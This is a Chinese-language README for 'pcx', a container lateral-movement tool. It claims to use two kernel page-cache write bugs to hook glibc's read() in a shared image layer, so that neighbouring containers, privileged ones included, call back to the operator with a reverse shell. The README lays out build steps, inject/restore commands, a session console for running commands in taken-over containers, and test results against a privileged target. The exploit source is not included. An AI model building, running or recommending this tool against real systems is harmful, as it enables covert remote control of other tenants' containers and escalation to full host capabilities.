# pcx

容器间横向移动工具。只需要普通容器权限（默认配置，无挂载、无特权），利用 Dirty Wrap (CVE-2026-145930) 或 Copy Fail (CVE-2026-31431) 往页缓存里写数据，改掉共享镜像层里 glibc 的 `read()` 入口。同一个镜像层的容器（包括 `--privileged` 特权容器）下一次调用 `read()` 时会回连到工具，并在它自己的容器里启动一个 shell。原进程继续正常运行，服务不中断。

目标容器不需要任何额外配置，只要和当前容器共用同一个镜像层，且宿主机满足上面两个漏洞之一。命中特权容器时拿到的 shell 直接继承它的全部 capabilities。

## 截图

`./pcx probe` 只读检查当前容器的 libc：`read()` 入口长什么样、cave 空间够不够、两个写漏洞在宿主机上哪个能用。不写任何东西。

![probe](images/probe.png)

注入后同层容器自动回连。`list` 查看已上线的容器（hostname 和 IP），`target` 选一个，`exec` 在它里面执行命令：

![sessions](images/sessions.png)

## 构建

```sh
sh build.sh
```

需要 `as`、`objcopy`、`python3`、`gcc`（带 `-static`）。产物是单个静态链接的 `pcx`。

## 用法

```sh
./pcx probe   [--libc PATH]
./pcx inject  [--lhost IP] [--lport 4444] [--max 254] [--backend auto|dirtywrap|afalg]
./pcx restore [--backend auto|dirtywrap|afalg]
```

- `probe`：只读探测 libc 布局和两个后端是否可用（dirtywrap = CVE-2026-145930，afalg = CVE-2026-31431）。
- `inject`：先起监听，再写入钩子并进入控制台。`--backend auto` 默认先用 dirtywrap，不可用再用 afalg。`--max` 是同时保留的会话上限，超出的连接会被立刻关闭，不影响对方容器里的服务。
- `restore`：把原始 `read()` 代码写回去，清零 cave。

`inject` 的控制台命令：

```text
list                 列出已回连的容器
target <n|all>       切换目标
exec <cmd>           发命令
unhook               恢复原始 read() 代码、清零 cave
quit                 退出
```

## 文件

| 文件 | 说明 |
| --- | --- |
| `hook.S` | 写进 libc cave 的 `read()` 钩子（329 字节） |
| `pcx.c` | 主程序：ELF 解析、prologue 识别、两个写后端、备份/恢复、会话管理 |
| `build.sh` | 用 `as` + `objcopy` 生成 `hook_blob.h`，再静态编译 |

## 说明

- 只做了 x86-64 + glibc。`read()` 的 prologue 认得三种：glibc 2.36/2.39、2.43、2.31/2.35；其它情况 `probe` 会报错退出，不写任何字节。
- 触发需要容器里的进程调用 glibc 的 `read()`。一直不调用 `read()` 的容器要等它调用或者等新进程起来。
- 影响的是所有共用这份 libc inode 的容器。不同基础镜像、静态链接或 musl 的容器不受影响。
- 钩子 fork 出的子进程用 TCP 回连到 `--lhost:--lport`，需要网络可达。
- 写入前会把原始 prologue 备份到 `/tmp/pcx_backup.bin`。`unhook` 或 `pcx restore` 会写回并校验。工具丢失时可以停掉使用该镜像层的容器后，在宿主机执行 `echo 3 > /proc/sys/vm/drop_caches`，或重启恢复。
- 输出带颜色，`NO_COLOR=1` 可关闭。
- 两个后端同时可用时会显示都是 available；afalg 需要宿主机能绑定 `authencesn(hmac(sha256),cbc(aes))`。

## 已验证环境

Ubuntu 24.04、glibc 2.39、Docker 29.1.3。从普通 uid 1000 容器注入，对 3 个同镜像容器测试：dirtywrap 和 afalg 后端都能注入成功，容器自动回连，原服务继续输出；超过 `--max` 的连接被关闭后容器仍正常运行；`unhook` / `restore` 后 `probe` 恢复 OK。

另外用一个 `--privileged` 容器（root，`CapEff: 000001ffffffffff`）做目标测试：它同样在下一次 `read()` 时回连并被管理器接管（容器内出现 `/bin/sh` 子进程），`/svc_read` 继续输出。

仅限在授权环境中使用。
